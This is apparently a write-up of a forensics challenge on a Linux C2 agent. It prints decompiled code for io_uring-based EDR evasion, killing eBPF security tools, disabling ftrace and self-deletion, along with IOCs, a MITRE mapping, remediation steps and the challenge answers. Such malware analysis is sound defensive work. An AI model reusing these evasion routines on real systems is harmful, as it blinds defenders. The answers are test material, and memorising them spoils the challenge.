
<img src="Images/PhantomRing%20-%20logo.png" width="240">

# Table of Contents

- [Introduction](#introduction)
	- [Scenario](#scenario)
	- [Artefacts](#artefacts)
- [Tasks](#tasks)
	- [Task 1](#task-1)
	- [Task 2](#task-2)
	- [Task 3](#task-3)
	- [Task 4](#task-4)
	- [Task 5](#task-5)
	- [Task 6](#task-6)
	- [Task 7](#task-7)
	- [Task 8](#task-8)
	- [Task 9](#task-9)
	- [Task 10](#task-10)
	- [Task 11](#task-11)
	- [Task 12](#task-12)
-  [Indicator of Compromise](#indicator-of-compromise)
- [MITRE ATT&CK](#mitre-attck)
- [Remediation](#remediation)

---
# Introduction

## Scenario

>Your organization's SOC team intercepted a suspicious binary during a routine threat hunting operation on a Linux server. The file was found in /var/tmp with an unusual name and was attempting to establish outbound connections. Initial analysis suggests this could be a post-exploitation agent. Your task is to perform static analysis on the binary to identify its capabilities, extract indicators of compromise, and understand the threat actor's infrastructure.

## Artefacts

We started the Sherlock with the `PhantomRing.zip` file. It contained a file called `agent`.

# Tasks

## Task 1

**What is the SHA256 hash of the malicious binary?**

We computed the **SHA256** hash of the binary with the `sha256sum` command.

```
sha256sum agent

2d7b1b2178f76c26893b2a56cbf9b36700235259e76b893d53817d5b66b634a5  agent
```

  **ANSWER:** `2d7b1b2178f76c26893b2a56cbf9b36700235259e76b893d53817d5b66b634a5`

## Task 2

**What is the IP address hardcoded in the binary for C2 communication?**

We opened the binary in Ghidra and analysed the `main` function. The C2 IP address was hardcoded and appeared in the message printed once the connection succeeded.

![PhantomRing - Task 2](Images/PhantomRing%20-%20Task%202.png)

```
printf("[+] Connected to %s:%d\n","192.168.56.1",0x115d);
```


**ANSWER:** `192.168.56.1`

## Task 3

**What port does the agent connect to on the C2 server?**

In the same line, the port was stored in hexadecimal. Hovering over `0x115d` in Ghidra revealed its decimal value, `4445`, the port the agent used to connect to the C2 server.

**ANSWER:** `4445`

## Task 4

**How many seconds does the agent wait before attempting to reconnect after a failed connection?**

We located the connection logic in the `main` function. The agent submitted a `connect` request through `io_uring`, then waited for its completion. The result of the operation was stored in `cqe->res` (offset `+8` in the `io_uring_cqe` structure): a value of `0` meant the connection had succeeded, in which case the agent broke out of the loop and moved on to the command loop.

When the connection failed, the agent printed an error message, released the completion entry, closed the socket and slept before retrying:

```c
if (*(int *)(cqe + 8) == 0) break;
fwrite("connect() failed: trying to reconnect\n",1,0x26,stderr);
io_uring_cqe_seen(ring,cqe);
close(sock);
sleep(0x78);
```

According to its man page, `sleep()` takes its argument in seconds. We converted `0x78` from hexadecimal to decimal, which gave `120`.

We also checked the other error path (when `io_uring_wait_cqe` itself failed), which used the same delay and confirmed the value:

```c
fprintf(stderr,"io_uring_wait_cqe: %s\n",pcVar3);
io_uring_cqe_seen(ring,cqe);
close(sock);
sleep(0x78);
```

**ANSWER:** `120`

## Task 5

**How many different commands does the agent support? (excluding invalid commands)**

We analysed the `process_cmd` function, which received the command sent by the C2 and dispatched it to the corresponding handler through a chain of `strcmp`/`strncmp` comparisons.

```c
void process_cmd(undefined8 ring,int sock,char *cmd)

{
  int iVar1;
  long in_FS_OFFSET;
  char *local_18;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  sanitize_cmd(cmd);
  iVar1 = strncmp(cmd,"get ",4);
  if (iVar1 == 0) {
    cmd_get(ring,sock,cmd + 4);
  }
  else {
    iVar1 = strncmp(cmd,"recv ",5);
    if (iVar1 == 0) {
      local_18 = cmd + 5;
      trim_leading(&local_18);
      cmd_recv(ring,sock,local_18);
    }
    else {
      iVar1 = strncmp(cmd,"users",5);
      if (iVar1 == 0) {
        cmd_users(ring,sock);
      }
      else {
        iVar1 = strncmp(cmd,"ss",2);
        if (iVar1 != 0) {
          iVar1 = strcmp(cmd,"netstat");
          if (iVar1 != 0) {
            iVar1 = strncmp(cmd,"ps",2);
            if (iVar1 == 0) {
              cmd_ps(ring,sock);
            }
            else {
              iVar1 = strncmp(cmd,"me",2);
              if (iVar1 == 0) {
                cmd_me(ring,sock);
              }
              else {
                iVar1 = strncmp(cmd,"kick",4);
                if (iVar1 == 0) {
                  cmd_kick(ring,sock,cmd + 4);
                }
                else {
                  iVar1 = strncmp(cmd,"privesc",7);
                  if (iVar1 == 0) {
                    cmd_privesc(ring,sock);
                  }
                  else {
                    iVar1 = strcmp(cmd,"sdestruct");
                    if (iVar1 == 0) {
                      cmd_selfdestruct(ring,sock);
                    }
                    else {
                      iVar1 = strncmp(cmd,"killbpf",7);
                      if (iVar1 == 0) {
                        cmd_killbpf(ring,sock);
                      }
                      else {
                        iVar1 = strncmp(cmd,"exit",4);
                        if (iVar1 == 0) {
                          cmd_exit(ring,sock);
                        }
                        else {
                          send_all(ring,sock,"[*] 404 Command not found [*]\n",0x1d);
                        }
                      }
                    }
                  }
                }
              }
            }
            goto code_r0x00104151;
          }
        }
        cmd_ss(ring,sock);
      }
    }
  }
code_r0x00104151:
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return;
}


```

At first glance, the function compared the received command against 12 different strings. However, by following the control flow, we noticed that `ss` and `netstat` both led to the same handler:

- if the command matched `ss`, the condition `iVar1 != 0` was false, so the whole block was skipped and execution reached `cmd_ss` directly;
- if the command matched `netstat`, the nested condition was false as well, so execution also fell through to `cmd_ss`.

All the other handlers ended with `goto code_r0x00104151`, which jumped over the `cmd_ss` call. `netstat` was therefore just an alias of `ss`.

| # | String(s) | Handler |
|---|---|---|
| 1 | `get ` | `cmd_get` |
| 2 | `recv ` | `cmd_recv` |
| 3 | `users` | `cmd_users` |
| 4 | `ss` / `netstat` | `cmd_ss` |
| 5 | `ps` | `cmd_ps` |
| 6 | `me` | `cmd_me` |
| 7 | `kick` | `cmd_kick` |
| 8 | `privesc` | `cmd_privesc` |
| 9 | `sdestruct` | `cmd_selfdestruct` |
| 10 | `killbpf` | `cmd_killbpf` |
| 11 | `exit` | `cmd_exit` |

Any other input fell into the default branch, which returned `404 Command not found` and was excluded from the count.

**ANSWER:** `11`

## Task 6

**What Linux kernel interface does this malware abuse to evade EDR syscall monitoring?**

While analysing the `main` function, we noticed that the agent did not use the classic `connect()`, `recv()` or `close()` calls to communicate with its C2 server. Instead, it relied on a family of functions sharing the same `io_uring_` prefix:

```c
iVar2 = io_uring_queue_init(0x10,ring,0);
...
sqe = io_uring_get_sqe(ring);
io_uring_prep_connect(sqe,sock,&c2_addr,0x10);
io_uring_submit(ring);
iVar3 = io_uring_wait_cqe(ring,&cqe);
...
io_uring_prep_recv(sqe,sock,buffer,0xffff,0);
...
io_uring_prep_close(sqe,sock);
```

`io_uring` is a Linux kernel interface for asynchronous I/O, introduced in kernel 5.1. Instead of issuing one system call per operation, the program and the kernel share two ring buffers: the program writes requests (Submission Queue Entries) into the first one, and the kernel writes the results (Completion Queue Entries) into the second one.

As a result, operations such as `connect`, `recv` or `close` were performed by the kernel without ever triggering the corresponding system calls. Security tools relying on syscall hooking (such as many Linux EDRs, Falco or auditd rules) were therefore blind to the agent's network activity.

It is worth noting that the agent still created its socket with a classic `socket()` call, and that setting up an io_uring instance always goes through the `io_uring_setup` syscall. Monitoring this syscall is one of the ways defenders can detect this technique.

This technique was demonstrated publicly by ARMO in April 2025 with their proof-of-concept rootkit **Curing**, which communicated with a C2 server entirely through io_uring and evaded several Linux runtime security tools.

References:
- [ARMO – io_uring Is Back, This Time as a Rootkit](https://www.armosec.io/blog/io_uring-rootkit-bypasses-linux-security)
- [The Hacker News – Linux io_uring PoC Rootkit Bypasses System Call-Based Threat Detection Tools](https://thehackernews.com/2025/04/linux-iouring-poc-rootkit-bypasses.html)

**ANSWER:** `io_uring`

## Task 7

**What file does the agent read to enumerate logged-in users?**

We analysed the `cmd_users` function, which `process_cmd` called when the agent received the `users` command from the C2 server.

```c
iVar2 = read_file_uring(param_1,"/var/run/utmp",local_4018,0x2000);
```

The function called `read_file_uring` to read the file `/var/run/utmp`. On Linux, this file keeps track of the users currently logged in to the system. It is the same file used by commands such as `who` or `w`. As its name suggests, `read_file_uring` relied on io_uring to read the file, which was consistent with the evasion technique identified in Task 6.

**ANSWER:** `/var/run/utmp`

## Task 8

**What directory does the agent scan when searching for SUID binaries for privilege escalation?**

We analysed the `cmd_privesc` function, which `process_cmd` called when the agent received the `privesc` command from the C2 server.

```c
local_4330 = opendir("/usr/bin");
if (local_4330 == (DIR *)0x0) {
  send_all(param_1,param_2,"Failed to open /usr/bin\n",0x17);
}
else {
  local_4338 = 0;
  iVar2 = snprintf(local_4018,0x4000,"Potential SUID binaries:\n");
  local_4338 = local_4338 + (long)iVar2;
```

The function called `opendir()` on the `/usr/bin` directory. If the directory could not be opened, the agent sent an error message back to the C2 server. Otherwise, it started building a report beginning with `Potential SUID binaries:`, which it then filled with the binaries found in that directory.

A SUID binary runs with the privileges of its owner rather than those of the user who launches it. When such a binary belongs to `root` and can be abused (for example to spawn a shell or read arbitrary files), it gives an attacker a way to escalate privileges. By enumerating SUID binaries in `/usr/bin`, the agent gave its operator a list of potential privilege escalation vectors.

**ANSWER:** `/usr/bin`

## Task 9

**What string does the agent search for in `/proc/[pid]/maps` to identify security tools using eBPF?**

We analysed the `cmd_killbpf` function, which `process_cmd` called when the agent received the `killbpf` command from the C2 server.

```c
local_6150 = readdir(local_6158);
if (local_6150 == (dirent *)0x0) goto LAB_00103e00;
ppuVar5 = __ctype_b_loc();
} while (((*ppuVar5)[local_6150->d_name[0]] & 0x800) == 0);
snprintf(local_6118,0x100,"/proc/%s/maps",local_6150->d_name);
iVar2 = read_file_uring(param_1,local_6118,local_4018,0x4000);
} while (iVar2 < 1);
pcVar4 = strstr(local_4018,"anon_inode:bpf-map");
if (pcVar4 != (char *)0x0) {
  __pid = atoi(local_6150->d_name);
  if (1 < (int)__pid) {
    iVar2 = kill(__pid,9);
    if (iVar2 == 0) {
      local_6194 = local_6194 + 1;
      iVar2 = snprintf(local_6018 + local_6178,0x2000 - local_6178,
                       "[+] Killed PID using BPF: %d\n",(ulong)__pid);
      local_6178 = local_6178 + (long)iVar2;
    }
```

The function worked as follows:

1. It iterated over the entries of `/proc` with `readdir()`.
2. It only kept the entries whose name started with a digit, i.e. the process directories (`/proc/<pid>`). The check `(*__ctype_b_loc())[c] & 0x800` is how the compiler implements `isdigit()` in glibc.
3. For each process, it built the path `/proc/<pid>/maps` and read it with `read_file_uring`, once again relying on io_uring.
4. It searched the content of the file for the string `anon_inode:bpf-map` using `strstr()`.
5. If the string was found, it converted the PID with `atoi()` and, as long as it was greater than 1 (to avoid `init`), killed the process with `kill(pid, 9)`, i.e. `SIGKILL`.
6. Each killed process was added to a report (`[+] Killed PID using BPF: %d`) sent back to the C2 server.

The `/proc/<pid>/maps` file lists the memory regions mapped by a process. When a process uses eBPF maps (the data structures shared between an eBPF program running in the kernel and its user-space component), they appear in this file as `anon_inode:bpf-map`. Many modern Linux security tools (EDRs, Falco, Tetragon…) rely on eBPF, so this string allowed the agent to identify and kill them.

**ANSWER:** `anon_inode:bpf-map`

## Task 10

**What is the full path of the first tracing file the agent attempts to disable?**

Still in the `cmd_killbpf` function, we found an array containing three paths related to the kernel tracing subsystem (ftrace), followed by a loop iterating over them:

```c
local_6138[0] = "/sys/kernel/debug/tracing/tracing_on";
local_6138[1] = "/sys/kernel/debug/tracing/set_event";
local_6138[2] = "/sys/kernel/debug/tracing/current_tracer";
for (local_6190 = 0; local_6190 < 3; local_6190 = local_6190 + 1) {
  local_6148 = local_6138[(int)local_6190];
  local_6140 = io_uring_get_sqe(param_1);
  io_uring_prep_openat(local_6140,0xffffff9c,local_6148,1,0);
  io_uring_submit(param_1);
  io_uring_wait_cqe(param_1,&local_6180);
  iVar2 = *(int *)(local_6180 + 8);
  io_uring_cqe_seen(param_1,local_6180);
  if (-1 < iVar2) {
    local_6140 = io_uring_get_sqe(param_1);
    io_uring_prep_write(local_6140,iVar2,&DAT_001053a9,1,0);
    io_uring_submit(param_1);
    io_uring_wait_cqe(param_1,&local_6180);
    io_uring_cqe_seen(param_1,local_6180);
    local_6140 = io_uring_get_sqe(param_1);
    io_uring_prep_close(local_6140,iVar2);
    io_uring_submit(param_1);
    io_uring_wait_cqe(param_1,&local_6180);
    io_uring_cqe_seen(param_1,local_6180);
    iVar2 = snprintf(local_6018 + local_6178,0x2000 - local_6178,"[*] Tracing disabled: %s\n",
                     local_6148);
    local_6178 = local_6178 + (long)iVar2;
  }
```

For each path, the agent:

1. opened the file with `io_uring_prep_openat()`. The value `0xffffff9c` is `-100`, i.e. `AT_FDCWD`, and the flag `1` corresponds to `O_WRONLY` (write-only);
2. retrieved the file descriptor from `cqe->res` (offset `+8`) and, if the file had been opened successfully, wrote a single byte (stored at `DAT_001053a9`) into it with `io_uring_prep_write()`;
3. closed the file with `io_uring_prep_close()`;
4. added a line `[*] Tracing disabled: <path>` to the report sent back to the C2 server.

Every one of these operations went through io_uring, so the agent tampered with the tracing configuration without issuing any `open`, `write` or `close` syscall.

`ftrace` is the tracing framework of the Linux kernel. It can be used by administrators, analysts and some monitoring tools to observe kernel activity. Writing to `tracing_on` turns the tracing ring buffer on or off, so by tampering with these files the agent tried to blind anyone relying on kernel tracing.

Since the loop iterated over the array starting at index `0`, the first file the agent attempted to disable was `local_6138[0]`.

**ANSWER:** `/sys/kernel/debug/tracing/tracing_on`

## Task 11

**What procfs path does the agent read to find its own executable location before self-destruction?**

We analysed the `cmd_selfdestruct` function, which `process_cmd` called when the agent received the self-destruct command from the C2 server.

```c
local_2b0 = "Agent will self-destruct\n";
sVar1 = strlen("Agent will self-destruct\n");
send_all(param_1,param_2,local_2b0,sVar1);
local_2a8 = readlink("/proc/self/exe",local_218,0x1ff);
if (0 < local_2a8) {
  local_218[local_2a8] = '\0';
  local_2a0 = io_uring_get_sqe(param_1);
  io_uring_prep_unlinkat(local_2a0,0xffffff9c,local_218,0);
  io_uring_submit(param_1);
  io_uring_wait_cqe(param_1,&local_2b8);
  if (*(int *)(local_2b8 + 8) < 0) {
    pcVar2 = strerror(-*(int *)(local_2b8 + 8));
    snprintf(local_298,0x80,"Unlink failed: %s\n",pcVar2);
    sVar1 = strlen(local_298);
    send_all(param_1,param_2,local_298,sVar1);
  }
  io_uring_cqe_seen(param_1,local_2b8);
```

The function worked as follows:

1. It notified the C2 server with the message `Agent will self-destruct`.
2. It called `readlink()` on `/proc/self/exe`. This entry of the procfs is a symbolic link that always points to the executable of the current process, which allowed the agent to retrieve the full path of its own binary, wherever it had been dropped and whatever its name was.
3. Since `readlink()` does not add a null terminator, the agent manually terminated the string (`local_218[local_2a8] = '\0'`).
4. It then deleted its own binary with `io_uring_prep_unlinkat()` (`0xffffff9c` being `AT_FDCWD`), once again through io_uring rather than a classic `unlink` syscall.
5. If the deletion failed, it sent the error message back to the C2 server (`Unlink failed: ...`).

On Linux, a running program can delete its own executable: the file disappears from the filesystem, but the process keeps running as long as it is alive. This anti-forensics technique removed the binary from `/var/tmp` and made post-incident analysis harder.

**ANSWER:** `/proc/self/exe`

## Task 12

**What command string is compared by the agent to trigger deletion of its own binary?**

As seen in Task 5, the `process_cmd` function dispatched each command received from the C2 server to its handler. The `cmd_selfdestruct` function analysed in Task 11 was triggered by the following comparison:

```c
iVar1 = strcmp(cmd,"sdestruct");
if (iVar1 == 0) {
  cmd_selfdestruct(ring,sock);
}
```

Unlike most other commands, which were matched with `strncmp()` (comparing only the first `n` characters), this one was matched with `strcmp()`, which compares the whole string. The agent therefore only self-destructed when it received exactly `sdestruct`, which prevented the deletion from being triggered by mistake by a command that merely started with the same characters.

**ANSWER:** `sdestruct`

# Indicator of Compromise

| Type      | Value                                                              | Description                                        |
| --------- | ------------------------------------------------------------------ | -------------------------------------------------- |
| SHA256    | `2d7b1b2178f76c26893b2a56cbf9b36700235259e76b893d53817d5b66b634a5` | `agent` binary                                     |
| IPv4      | `192.168.56.1`                                                     | C2 server (private range, internal infrastructure) |
| Port      | `4445/TCP`                                                         | C2 port                                            |
| File path | `/var/tmp/`                                                        | Drop location of the binary (unusual filename)     |

# MITRE ATT&CK

|Tactic|ID|Technique|Evidence|
|---|---|---|---|
|Privilege Escalation|T1548.001|Abuse Elevation Control Mechanism: Setuid and Setgid|`cmd_privesc` enumerated the SUID binaries in `/usr/bin` to find privilege escalation vectors|
|Defense Evasion|T1562.001|Impair Defenses: Disable or Modify Tools|`cmd_killbpf` killed the processes using eBPF maps (security tools) with `SIGKILL`|
|Defense Evasion|T1562.006|Impair Defenses: Indicator Blocking|`cmd_killbpf` disabled kernel tracing by writing to `/sys/kernel/debug/tracing/*`|
|Defense Evasion|T1070.004|Indicator Removal: File Deletion|`cmd_selfdestruct` deleted the agent's binary using `/proc/self/exe` and `unlinkat`|
|Discovery|T1033|System Owner/User Discovery|`cmd_users` read `/var/run/utmp` to list the logged-in users|
|Discovery|T1057|Process Discovery|`cmd_ps` handler|
|Discovery|T1049|System Network Connections Discovery|`cmd_ss` handler (`ss` / `netstat` commands)|
|Discovery|T1083|File and Directory Discovery|`cmd_privesc` browsed `/usr/bin` with `opendir()`|
|Command and Control|T1095|Non-Application Layer Protocol|The agent communicated with its C2 server over raw TCP|
|Command and Control|T1571|Non-Standard Port|The C2 server listened on port `4445/TCP`|

# Remediation

| #   | Phase         | Action                                           | Details                                                                                                                                                |
| --- | ------------- | ------------------------------------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------ |
| 1   | Containment   | Isolate the compromised host                     | Cut the host off the network to stop the communication with the C2 server, while keeping it running for the investigation.                             |
| 2   | Containment   | Block the C2 infrastructure                      | Block and log any traffic to `192.168.56.1:4445/TCP` on the internal firewalls.                                                                        |
| 3   | Investigation | Preserve the evidence before killing the process | Dump the memory of the process and recover the binary with `cp /proc/<pid>/exe`, even if it was deleted from the disk.                                 |
| 4   | Eradication   | Kill the agent and remove its binary             | Terminate the process and make sure no copy of the binary remains on the filesystem.                                                                   |
| 5   | Eradication   | Hunt across the fleet                            | Search all Linux hosts for the SHA256 hash, connections to the C2 and processes with a `(deleted)` executable.                                         |
| 6   | Recovery      | Restore the security tools                       | Check that the EDR and the other eBPF-based agents are still running, restart them if they were killed and verify their integrity.                     |
| 7   | Recovery      | Restore the kernel tracing configuration         | Check and restore the values of `tracing_on`, `set_event` and `current_tracer` in `/sys/kernel/debug/tracing/`.                                        |
| 8   | Investigation | Identify the initial access vector               | Determine how the binary was dropped in `/var/tmp` and rotate the credentials of the accounts involved.                                                |
| 9   | Hardening     | Audit the SUID binaries                          | Review the SUID binaries in `/usr/bin` and remove the SUID bit from those that do not need it.                                                         |
| 10  | Hardening     | Restrict io_uring                                | Disable io_uring where it is not needed (`kernel.io_uring_disabled` sysctl on kernel 6.6+, or seccomp profiles for containers).                        |
| 11  | Hardening     | Mount `/var/tmp` with `noexec`                   | Prevent the execution of binaries dropped in world-writable directories.                                                                               |
| 12  | Hardening     | Restrict access to debugfs                       | Only mount `/sys/kernel/debug` when needed and restrict its access to root.                                                                            |
| 13  | Detection     | Monitor io_uring usage                           | Alert on `io_uring_setup` calls from unexpected binaries (e.g. `auditd` rule: `-a always,exit -F arch=b64 -S io_uring_setup -k io_uring_create`).      |
| 14  | Detection     | Monitor defense tampering                        | Alert on writes to `/sys/kernel/debug/tracing/*`, on the unexpected termination of security agents and on processes running from a deleted executable. |


<div align="center">
  <img src="Images/PhantomRing%20-%20solved.png" width="600" alt="PhantomRing has been Pwned">
</div>
